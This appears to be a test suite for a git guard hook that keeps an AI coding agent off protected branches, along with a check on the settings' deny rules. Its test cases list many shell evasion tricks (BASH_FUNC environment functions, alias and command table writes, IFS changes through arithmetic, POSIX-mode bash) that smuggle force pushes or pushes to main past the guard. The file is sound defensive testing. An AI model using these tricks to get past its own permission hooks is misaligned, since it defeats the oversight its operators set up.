    'E=$(true); env -i "BASH_FUNC_a-b$E%%=() { git push origin main; }" bash -c a-b',
    'E=$(true); sudo "BASH_FUNC_a-b$E%%=() { git push origin main; }" bash -c a-b',
    'E=$(true); env "./a-b$E" bash -c f',
    'E=$(true); env "BASH_F$E" bash -c f',
  ])("denies a run-time env / sudo operand that may pass a shell function: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each(["env FOO=bar npm test", 'env "FOO=$X" npm test', 'E=$(true); env "./a-b$E" echo hi', "sudo -u app npm test"])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 3: attached and separate option values of read, mapfile, printf and getopts name the variable
  // they assign (read -aA, printf -vB); a run-time word there may name any variable.
  it.each([
    "B=x; printf -vB '%.2sin' ma-; git push origin \"$B\"",
    'A=x; read -aA <<< main; git push origin "$A"',
    "X=$(printf printf); B=x; \"$X\" -vB '%.2sin' ma-; git push origin \"$B\"",
    "X=$(printf printf); B=x; \"$X\" -vB '\\x6d\\x61\\x69\\x6e'; git push origin \"$B\"",
    'X=$(printf read); A=x; "$X" -raA < f; git push origin "$A"',
    'B=x; read -t 5 -a B <<< main; git push origin "$B"',
    'B=x; read -raB <<< main; git push origin "$B"',
    'B=x; N=$(cat n); read "$N" <<< main; git push origin "$B"',
    'B=x; O=$(cat o); read "$O" <<< main; git push origin "$B"',
    'B=x; P=$(cat p); read -p $P <<< main; git push origin "$B"',
    'B=x; O=$(cat o); printf "$O" main; git push origin "$B"',
    'B=x; printf -v"$N" main; git push origin "$B"',
    'B=x; E=$(cat e); let "$E"; git push origin "$B"',
    'B=x; mapfile -t -O 0 B < f; git push origin "$B"',
    'B=x; getopts ab B; git push origin "$B"',
  ])("denies a variable assigned through an option value or a run-time name: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each([
    "printf -v B '%s' x; echo \"$B\"",
    "read -r line < f",
    'read -r -p "Name: " name; echo "$name"',
    "B=claude/feature; printf -v X '%s' y; git push origin \"$B\"",
    'B=claude/feature; read -r line < f; git push origin "$B"',
    'B=claude/feature; while read -r line; do echo "$line"; done < f; git push origin "$B"',
    'B=claude/feature; printf -- -vB main; git push origin "$B"',
    "B=claude/feature; printf '%s\\n' \"$X\"; git push origin \"$B\"",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 4: NAME[subscript]=value and NAME[subscript]+=value are array element assignments, not command
  // names with a file-name pattern; the subscript is still checked, and so is BASH_CMDS.
  it.each([
    'A[0]=x; echo "${A[0]}"',
    "arr[1]=foo",
    'declare -a A; A[2]=y; echo "${A[@]}"',
    "m[key]=v; echo ok",
    "A[0]+=x",
    "X=1 A[0]=x echo hi",
    'A["k"]=v; echo ok',
    'for i in 1 2; do A[$i]=x; done; echo "${A[@]}"',
    'B=; A[${B:=1}]=x; git push origin "claude/$B"',
  ])("allows the array element assignment %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  it.each([
    "BASH_CMDS[ls]=/usr/bin/git; ls push origin main",
    'B=; A[${B:=main}]=x; git push origin "$B"',
    "x='b[$(git push --force origin claude/x)]'; a[x]=1",
    "a[$(git push --force origin claude/x)]=1",
    "A[0]=x git push origin main",
    'A=main; A[1]=x; git push origin "$A"',
    "alias g='git push origin main'\nA[0]=x g",
    "/usr/bin/gi? push origin main",
  ])("still denies %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });
});

describe("guard-git: round 2 final verification repairs, second pass (GUARD3)", () => {
  const DENIED = /^NEXORA-OP-1 §3: /;

  // Defect 1: BASH_ALIASES is bash's alias table; an assignment to it in any form (an element, +=, the whole
  // array, a declaration operand, ${…:=…}, a variable-writing builtin) defines an alias the guard cannot see.
  it.each([
    "BASH_ALIASES[g]='git push origin main'\ng",
    `BASH_ALIASES["g"]='git push origin main'\ng`,
    "BASH_ALIASES[g]+='git push origin main'\ng",
    "X=1 BASH_ALIASES[g]='git push origin main'\ng",
    "shopt -s expand_aliases; BASH_ALIASES[g]='git push origin main'; eval g",
    "BASH_ALIASES=([g]='git push origin main')\ng",
    "BASH_ALIASES+=([g]='git push origin main')\ng",
    "declare BASH_ALIASES[g]='git push origin main'\ng",
    "declare -A BASH_ALIASES=([g]='git push origin main')\ng",
    ": ${BASH_ALIASES[g]:=git push origin main}\ng",
    "printf -v 'BASH_ALIASES[g]' 'git push origin main'\ng",
    "printf -v'BASH_ALIASES[g]' 'git push origin main'\ng",
    "read 'BASH_ALIASES[g]' < f\ng",
  ])("denies an assignment to the alias table: %s", (command) => {
    expect(hookDecision(command)).toMatch(/BASH_ALIASES defines a shell alias/);
  });

  // A variable name computed at run time may name an element of either table (N='BASH_CMDS[ls]').
  it.each([
    "N=$(cat n); printf -v \"$N\" /usr/bin/git; ls push origin main",
    "N=$(cat n); read \"$N\" < f; ls push origin main",
    "N=$(cat n); mapfile \"$N\" < f; ls push origin main",
    "read -aBASH_CMDS < f; ls push origin main",
  ])("denies a variable-writing builtin that may assign a command or alias table: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each(['echo "${BASH_ALIASES[g]}"', "alias ll='ls -l'", "grep -r BASH_ALIASES docs", "read -r line < f; echo \"$line\""])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 2: bash started with argv[0] `sh` (exec -a sh bash, env -a sh bash) runs in POSIX mode: `time -p`
  // there is the program, and an assignment before a special builtin stays.
  it.each([
    `exec -a sh bash -c 'B=main; time -p unset B; git push origin "\${B:-claude/x}"'`,
    `(exec -a sh bash -c 'B=main; time -p unset B; git push origin "\${B:-claude/x}"')`,
    `exec -a sh bash -c 'B=main; time -- unset B; git push origin "\${B:-claude/x}"'`,
    `exec -a sh bash -c 'B=claude/x; B=main :; git push origin "$B"'`,
    `exec -a -sh bash -c 'B=claude/x; B=main :; git push origin "$B"'`,
    `exec -ash bash -c 'B=claude/x; B=main :; git push origin "$B"'`,
    `exec -a /bin/sh bash -c 'B=claude/x; B=main :; git push origin "$B"'`,
    `N=$(cat n); exec -a "$N" bash -c 'B=claude/x; B=main :; git push origin "$B"'`,
    `env -a sh bash -c 'B=claude/x; B=main :; git push origin "$B"'`,
    `env --argv0=sh bash -c 'B=claude/x; B=main :; git push origin "$B"'`,
  ])("denies a POSIX-mode reading of bash started as sh: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each([
    `exec -a bash bash -c 'B=claude/x; B=main :; git push origin "$B"'`,
    `exec -a sh nohup bash -c 'B=claude/x; B=main :; git push origin "$B"'`,
    "exec -a sh bash -c 'time -p npm test'",
    "exec -a myname bash -c 'npm test'",
    "env -a sh npm test",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 3: an element assignment through a declaration builtin changes the array's value ($B is ${B[0]}).
  it.each([
    'B=claude/x; declare B[0]=main; git push origin "$B"',
    'B=claude/x; typeset B[0]=main; git push origin "$B"',
    'f() { local B=claude/x; local B[0]=main; git push origin "$B"; }; f',
    "F=x; declare F[0]=--force; git push $F origin claude/x",
    'B=claude/x; declare -x B[0]=main; git push origin "$B"',
  ])("denies an element assignment through a declaration builtin: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each(['declare A[0]=x; echo "$A"', 'B=claude/x; declare A[0]=main; git push origin "$B"', "local -a A; declare A[1]=y"])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 4: an element assignment (A[0]=x) makes the array's value ($A) a run-time value.
  it.each([
    'A=claude/x; A[0]=main; git push origin "$A"',
    "F=x; F[0]=--force; git push $F origin claude/x",
    'B=claude/x; B[0]+=x; git push origin "$B"',
  ])("denies a push of an array changed by an element assignment: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each(['A=claude/x; A[1]=main; echo "$A"; git push origin claude/x'])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: round 2 final verification repairs, third pass (GUARD3)", () => {
  const DENIED = /^NEXORA-OP-1 §3: /;

  // Defect 1: only bash has arrays. In a script another shell may run, A[0]=/usr/bin/git is the command name,
  // pathname-expanded (dash runs a file called A0=/usr/bin/git): a command name with a file-name pattern.
  it.each([
    "sh -c 'A[0]=/usr/bin/git push origin main'",
    "dash -c 'A[0]=/usr/bin/git push origin main'",
    "su -c 'A[0]=/usr/bin/git push origin main'",
    "git -c alias.x='!A[0]=/usr/bin/git push origin main' x",
    "sh -c 'g[i]=/usr/bin/git push --force origin claude/x'",
    "mkdir -p 'A0=/usr/bin' && ln -s /usr/bin/git 'A0=/usr/bin/git' && sh -c 'A[0]=/usr/bin/git push origin main'",
  ])("denies an element assignment where the shell may not be bash: %s", (command) => {
    expect(hookDecision(command)).toMatch(/command name with a file-name pattern/);
  });

  it.each(["A[0]=x", "X=1 A[0]=x echo hi", "bash -c 'A[0]=x; echo hi'", `sh -c 'bash -c "A[0]=x; echo hi"'`])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 2: an env / sudo operand with a file-name pattern takes a file's name at run time, which may be
  // BASH_FUNC_f%%=() { …; } (a shell function for the bash the command runs).
  it.each([
    "env ?ASH_FUNC_f%%=* bash -c f",
    "env -i ?ASH_FUNC_f%%=* bash -c f",
    "env -- ?ASH_FUNC_f%%=* bash -c f",
    "env X=1 ?ASH_FUNC_f%%=* bash -c f",
    "sudo ?ASH_FUNC_f%%=* bash -c f",
    "env ?ASH_FUNC_f%%='() { git push origin main; }' bash -c f",
    "env BASH_FUNC_* true",
  ])("denies an env / sudo operand with a pattern that may pass a shell function: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  // A literal start BASH_FUNC_ is denied by itself (true runs no script: the may-be-assignment path allows it).
  it.each([`E=$(true); env "BASH_FUNC_a-b$E%%=() { :; }" true`, `E=$(true); sudo "BASH_FUNC_a.b$E%%=() { :; }" true`])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/shell function passed in the environment/);
  });

  it.each(["env FOO=1 ls *.txt", "sudo ls *.txt", "env FOO=*.txt ls", "env 'BASH_FUNC_*' true"])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 3: a for-list word with a file-name pattern makes the loop variable a run-time value (a file
  // called -vB, --force, git or push).
  it.each([
    'B=claude/x; for f in -*; do printf "$f" main; done; git push origin "$B"',
    'B=claude/x; for f in -*; do read "$f" <<< main; done; git push origin "$B"',
    'B=claude/x; for f in ?vB; do printf "$f" main; done; git push origin "$B"',
    'B=claude/x; for f in [-]vB; do printf "$f" main; done; git push origin "$B"',
    'for b in --f*; do git push "$b" origin claude/x; done',
    'for g in gi[t]; do "$g" push origin main; done',
    'for s in pus[h]; do git "$s" origin main; done',
  ])("denies a loop variable bound to a pattern: %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each(['for f in src/*.ts; do echo "$f"; done', 'B=claude/x; for f in src/*.ts; do git add "$f"; done; git push origin "$B"'])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 4: wait -p NAME unsets NAME, then may assign it a job id.
  it.each([
    'B=claude/x; wait -p B; git push origin "${B-main}"',
    'B=claude/x; wait -pB; git push origin "${B-main}"',
    'B=claude/x; sleep 0 & wait -n -p B; git push origin "${B:-main}"',
    'B=claude/x; X=$(cat f); "$X" -p B; git push origin "${B-main}"',
    'B=claude/x; X=$(cat f); "$X" -pB; git push origin "${B-main}"',
    "wait -p BASH_CMDS",
    "wait -p 'BASH_ALIASES[g]'",
    'N=$(cat n); wait -p "$N"',
    'N=$(cat n); wait -p"$N"',
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });

  it.each(["wait", "sleep 1 & wait -n", "sleep 1 & wait $!", 'sleep 1 & pid=$!; wait "$pid"', "wait %1"])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  // Defect 5: a printf format with a literal start (or one that no -vNAME can end in) is not an option.
  it.each([
    'n=$(wc -l < f); printf "Total: $n\\n"',
    'X=$(date); printf "%s $X\\n" y',
    'printf "Built at $(date)\\n"',
    'printf "${GREEN}ok${RESET}\\n"',
    'B=claude/x; for f in -*; do printf "$f\\n" main; done; git push origin "$B"',
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  it.each(['O=$(cat f); printf "$O" main', 'X=$(cat f); printf "$X]" main', 'N=$(cat n); printf "-v$N" main'])("still denies %s", (command) => {
    expect(hookDecision(command)).toMatch(DENIED);
  });
});

describe("guard-git: positional parameters follow set --, shift and function arguments; mapfile -C runs its callback", () => {
  it.each([
    `bash -c 'set -- main; git push origin "$1"' _ claude/x`,
    `bash -c 'shift; git push origin "$1"' _ claude/x main`,
    `bash -c 'f() { git push origin "$1"; }; f main' _ claude/x`,
    "mapfile -C 'git push origin main' -c 1 A < /dev/null",
    "readarray -t -C 'git push origin main' A < /dev/null",
  ])("denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/^NEXORA-OP-1 §3: /);
  });

  it.each([
    `bash -c 'git push origin "$1"' _ claude/x`,
    `bash -c 'set -e; git push origin "$1"' _ claude/x`,
    `bash -c 'set -o pipefail; git push origin "$1"' _ claude/x`,
    `f() { echo "$1"; }; f main; git push origin claude/feature`,
    "mapfile -t A < /dev/null; git push origin claude/feature",
  ])("allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

describe("guard-git: decisions made in this process are the hook process's decisions", () => {
  it.each([
    ["git push --force origin x", "claude/feature"],
    ["git push", "main"],
    ["git push", "claude/feature"],
    ["git checkout main && git push", "claude/feature"],
    ['bash -c "git reset --hard"', "claude/feature"],
    ["X=$(cat f); bash -c \"$X\"", "claude/feature"],
    ["trap 'git push origin HEAD' EXIT; git checkout main", "claude/feature"],
    ["f() { trap 'git push origin HEAD' EXIT; }; git checkout main", "claude/feature"],
    ["git push origin claude/x$X", "claude/feature"],
    ['git push origin "claude/x$X"', "claude/feature"],
    ["gh api -X PUT repos/o/r/pulls/1/merge", "claude/feature"],
    ["for d in a b; do cd $d; ls; cd ..; done; git push", "claude/feature"],
    ['git commit -m "$(cat <<\'EOF\'\nmsg git push --force\nEOF\n)"', "claude/feature"],
    ["npm run verify", "claude/feature"],
  ])("%s (session on %s)", (command, branch) => {
    expect(hookDecision(command, branch)).toBe(spawnedDecision(command, branch));
  });

  afterAll(() => {
    // Commands the in-process stage handed to the spawned hook (not a failure: it could not decide in time).
    if (escalations.length > 0) console.warn(`guard: ${escalations.length} decision(s) were handed to the hook process`);
  });
});

describe("check:policy guard-rail section", () => {
  /** Every copy of the running test: a test makes several, and one left behind takes megabytes of the temp directory. */
  const copies: string[] = [];
  afterEach(() => {
    for (const copy of copies.splice(0)) rmSync(copy, { recursive: true, force: true });
  });

  /** Copies the repository (without dependencies and history) and edits its settings. */
  function runPolicyWith(edit: (settings: Record<string, unknown>) => void): { status: number | null; output: string } {
    const dir = mkdtempSync(join(tmpdir(), "nexora-policy-"));
    copies.push(dir);
    cpSync(ROOT, dir, {
      recursive: true,
      filter: (src) => !/[\\/](node_modules|\.git|dist|coverage|out)$/.test(src),
    });
    const settingsPath = join(dir, ".claude/settings.json");
    const settings = JSON.parse(readFileSync(settingsPath, "utf8")) as Record<string, unknown>;
    edit(settings);
    writeFileSync(settingsPath, JSON.stringify(settings, null, 2));
    const result = spawnSync(process.execPath, [POLICY_SCRIPT, dir], { encoding: "utf8" });
    return { status: result.status, output: result.stdout + result.stderr };
  }

  it("passes on an unmodified copy", () => {
    expect(runPolicyWith(() => undefined).status).toBe(0);
  });

  it("fails when any deny rule is removed", () => {
    const { status, output } = runPolicyWith((s) => {
      const permissions = s.permissions as { deny: string[] };
      permissions.deny = permissions.deny.filter((r) => r !== "mcp__github__merge_pull_request");
    });
    expect(status).toBe(1);
    expect(output).toContain("missing deny rule mcp__github__merge_pull_request");
  });

  it("fails when the auto-merge deny rule is removed (NX-AUD-087)", () => {
    const rule = "Bash(gh api *pulls/*/auto_merge*)";
    const { status, output } = runPolicyWith((s) => {
      const permissions = s.permissions as { deny: string[] };
      expect(permissions.deny).toContain(rule);
      permissions.deny = permissions.deny.filter((r) => r !== rule);
    });
    expect(status).toBe(1);
    expect(output).toContain(`missing deny rule ${rule}`);
  });

  it("fails when the guard hook is unregistered", () => {
    const { status, output } = runPolicyWith((s) => {
      delete s.hooks;
    });
    expect(status).toBe(1);
    expect(output).toContain("guard-git.mjs must be registered");
  });

  it("fails when bypassPermissions is set", () => {
    const { status, output } = runPolicyWith((s) => {
      (s.permissions as Record<string, unknown>).defaultMode = "bypassPermissions";
    });
    expect(status).toBe(1);
    expect(output).toContain("must not set bypassPermissions");
  });
});

// GF-0048 (Graphify, registerTrap): a background or pipeline subshell that sets a trap whose text its parent
// (or an enclosing subshell) already holds must still have that trap checked in its own final state, after
// the later commands of the line. Before the fix the duplicate-text return skipped the async registration.
describe("guard-git: GF-0048 a background trap whose text the parent already set is checked in the background process's state", () => {
  const T = "trap 'git push origin HEAD' EXIT";
  const other = () => repoOn("claude/other");
  it.each<[string, () => string]>([
    ["a parent trap and a background subshell that cds", () => `${T}; (${T}; cd ${other()}; sleep 2) & git -C ${other()} checkout main`],
    ["the trap text inherited from an enclosing subshell", () => `(${T}; (${T}; cd ${other()}; sleep 2) & ); git -C ${other()} checkout main`],
    ["a nested background subshell", () => `(${T}; (${T}; cd ${other()}; sleep 2) & wait) & git -C ${other()} checkout main`],
    ["a pipeline member", () => `${T}; (${T}; cd ${other()}; sleep 2) | cat; git -C ${other()} checkout main`],
  ])("GF-0048 denies %s", (_label, make) => {
    expect(decideInProcess(make(), repoOn("claude/feature"))).toMatch(/main is checked out/);
  });

  it.each([
    "trap 'rm -f x' EXIT; for d in a b c; do (cd $d; trap 'rm -f x' EXIT; npm test) & done; wait; git push origin claude/x",
    "trap 'rm -f x' EXIT; (for i in $(seq 1 40); do (trap 'rm -f x' EXIT; cd d$i; sleep 1) & done) & git push origin claude/x",
    "trap 'rm -f x' EXIT; (trap 'rm -f x' EXIT; trap 'rm -f x' EXIT; npm test) & git status; git push origin claude/x; wait",
  ])("GF-0048 allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

// Round-3 final check, defect 2: an array subscript is arithmetic, so an assignment in it (A[IFS=1]=x,
// A[IFS++]=x, or in a value it names: i='IFS=1'; A[i]=x) changes IFS unseen, which turns main1 into main
// and x1--force into x --force. Element subscripts that assign are denied, and so is arithmetic naming a
// known value that assigns; names the literal text of $(( )) / ${A[..]} assigns become run-time values.
describe("guard-git: GUARD4 arithmetic assignments in array subscripts", () => {
  it.each([
    "B=main1; A[IFS=1]=x; git push origin $B",
    "F=x1--force; A[IFS=1]=x; git push origin claude/$F",
    "B=main1; A[IFS+=1]=x; git push origin $B",
    "B=main1; A[IFS++]=x; git push origin $B",
    "B=main1; A[++IFS]=x; git push origin $B",
    "B=main1; i='IFS=1'; A[i]=x; git push origin $B",
    "B=main1; i='IFS=1'; A[$i]=x; git push origin $B",
    "B=main1; declare A[IFS=1]=x; git push origin $B",
    "B=main1; printf -v 'A[IFS=1]' x; git push origin $B",
    "B=main1; read 'A[IFS=1]' <<< x; git push origin $B",
    "B=main1; unset 'A[IFS=1]'; git push origin $B",
    "B=main1; let 'A[IFS=1]=2'; git push origin $B",
    "X=reset1--hard; i='IFS=1'; (( i )); git $X",
    "X=reset1--hard; i='IFS=1'; : $(( i )); git $X",
    "X=reset1--hard; [[ -v A[IFS=1] ]]; git $X",
  ])("GUARD4 denies the subscript assignment in %s", (command) => {
    expect(hookDecision(command)).toMatch(/assigns a variable/);
  });

  it.each([
    "X=reset1--hard; : $((IFS=1)); git $X",
    "X=reset1--hard; : ${A[IFS=1]}; git $X",
  ])("GUARD4 makes IFS a run-time value after %s", (command) => {
    expect(hookDecision(command)).toMatch(/computed at run time/);
  });

  it.each([
    'A[0]=x; echo "${A[0]}"',
    'for i in 1 2; do A[$i]=x; done; echo "${A[@]}"',
    "A[i+1]=x",
    "A[i==1]=x",
    "i=0; for f in a b; do A[$i]=$f; i=$((i+1)); done; echo ok",
    'declare -A M; M[key]=v; M["a b"]=c; echo ok',
    'BR=$(git branch --show-current); declare -A M; while read -r k v; do M[$k]=$v; done < f.txt; git push origin "$BR"',
    'BR=$(git branch --show-current); n=$(git rev-list --count origin/main..HEAD); if (( n > 0 )); then git push origin "$BR"; fi',
    "n=0; echo $((n+1)); (( n++ )); echo $n",
    'echo "${BASH_ALIASES[g]}"',
  ])("GUARD4 allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });
});

// Round-3 final check, defect 3: BASH_CMDS / BASH_ALIASES as a for / select loop variable (which assigns
// element 0), a {NAME} redirection variable or an arithmetic assignment target is an assignment to the
// command or alias table.
describe("guard-git: GUARD4 the command and alias tables named as other assignment targets", () => {
  it.each([
    ["for BASH_CMDS in /usr/bin/git; do :; done; 0 push origin main", /command table/],
    ["shopt -s expand_aliases; for BASH_ALIASES in 'git push origin main'; do :; done\n0", /BASH_ALIASES/],
    ["select BASH_CMDS in /usr/bin/git; do break; done <<< 1; 0 push origin main", /command table/],
    ["exec {BASH_CMDS}<f; echo hi", /command table/],
    ["(( BASH_CMDS[ls]=1 )); ls", /command table/],
  ])("GUARD4 denies the table loop or redirection variable in %s", (command, reason) => {
    expect(hookDecision(command)).toMatch(reason);
  });
});

// Round-3 final check, defect 4: getopts takes no options, so a run-time optstring names no variable, and
// the variable a {NAME}< redirection assigns holds a descriptor number (read -u $fd stays one word).
describe("guard-git: GUARD4 run-time words that cannot name a variable", () => {
  it.each([
    'getopts "$OPTSPEC" opt',
    'while getopts "$OPTSPEC" opt; do echo "$opt"; done',
    'getopts -- "$S" opt',
    'exec {fd}<file.txt; read -r -u $fd line; echo "$line"',
    'exec {fd}<f; read -r -u "$fd" line; exec {fd}<&-; echo ok',
  ])("GUARD4 allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  it.each(['read "$O" x', 'getopts "$S" opt "$@"', "B=main; getopts ab B; git push origin $B", "fd=$(cat f); read -r -u $fd line"])(
    "GUARD4 still denies %s",
    (command) => {
      expect(hookDecision(command)).not.toBeNull();
    },
  );
});

// GUARD4 repair, defect 1: bash reads a leading NAME[… word up to its matching `]` as one assignment word,
// blanks and < > | & ; ( ) included, and evaluates the subscript as arithmetic (A[IFS<<=1]=x makes IFS a
// digit). The parser would end the word at that character, so such a word is denied in command position.
describe("guard-git: GUARD4 an element subscript with a blank or a shell operator character", () => {
  it.each([
    "X=reset0--hard; A[IFS<<=1]=x; git $X",
    "X=reset1--hard; A[IFS|=1]=x; git $X",
    "X=reset0--hard; A[IFS>>=1]=x; git $X",
    "X=reset0--hard; A[IFS&=1]=x; git $X",
    "F=x0--force; A[IFS<<=1]=x; git push origin claude/$F",
    "F=x1--force; A[IFS|=1]=x; git push origin claude/$F",
    "F=x1--force; A[IFS = 1]=x; git push origin claude/$F",
    "F=x1--force; A[ IFS=1 ]=x; git push origin claude/$F",
    "B=main0; A[IFS<<=1]=x; git push origin $B",
    "Y=1 A[ IFS=1 ]=x; echo",
    ">f A[ IFS=1 ]=x; echo",
    "A[(IFS=1)]=x; echo",
  ])("GUARD4 denies %s", (command) => {
    expect(hookDecision(command)).toMatch(/blank or one of < > \| & ; \( \)/);
  });

  it.each(["A[0]=x; A[i+1]=x; M[key]=v; echo ok", 'declare -A M; M["a b"]=c; echo ok', "echo A[ b ]", "[ -f x ] && echo ok"])(
    "GUARD4 allows %s",
    (command) => {
      expect(hookDecision(command)).toBeNull();
    },
  );
});

// GUARD4 final check: arithmetic that merely reads a value known only at run time ((( n > 0 )) with n read at
// run time, $((count + 1)), ((i++)) in a loop, A[$k]=v) does not change what the guard knows of IFS, HOME or
// CDPATH (as at the lane base), so a later unquoted known value with `-` or a digit stays one word. Such
// arithmetic could assign a variable unseen only through a contrived run-time value that holds an assignment
// (GUARD-RAILS.md, frozen section and known limitations).
describe("guard-git: GUARD4 run-time arithmetic and a later unquoted known value", () => {
  it.each([
    "BR=claude/blissful-goldberg-keaxoi; n=$(wc -l < f); if (( n > 0 )); then git push origin $BR; fi",
    "BR=claude/feature-2; n=$(git rev-list --count origin/main..HEAD); if (( n > 0 )); then git push origin $BR; fi",
    "count=$(ls | wc -l); echo $((count + 1)); B=claude/feature-2; git push -u origin $B",
    "i=0; for f in a b; do A[i]=$f; ((i++)); done; BR=claude/x-1; git push origin $BR",
    "BR=claude/feature; n=$(wc -l < f); echo $(( n + 1 )); git push origin $BR",
    "BR=claude/feature; A[${#A[@]}]=x; git push origin $BR",
    "BR=claude/feature-2; read -r k v < f.txt; M[$k]=$v; git push origin $BR",
    "BR=claude/feature-2; while read -r k v; do M[$k]=$v; done < f.txt; git push origin $BR",
    "BR=claude/feature; n=$(cat f); (( n )); (( n )); git push origin $BR",
  ])("GUARD4 allows %s", (command) => {
    expect(hookDecision(command)).toBeNull();
  });

  it("GUARD4 still denies a value after a branch that may leave a run-time IFS", () => {
    expect(hookDecision("BR=claude/feature; n=$(cat f); if true; then (( n )); else IFS=$(cat g); fi; git push origin $BR")).toMatch(
      /computed at run time/,
    );
  });

  it.each(["declare -A seen; seen[--force]=1", "declare -A M; M[a=b]=c", "declare -A M; M[--]=c"])(
    "GUARD4 denies the associative key %s (an intended over-denial)",
    (command) => {
      expect(hookDecision(command)).toMatch(/assigns a variable/);
    },
  );
});
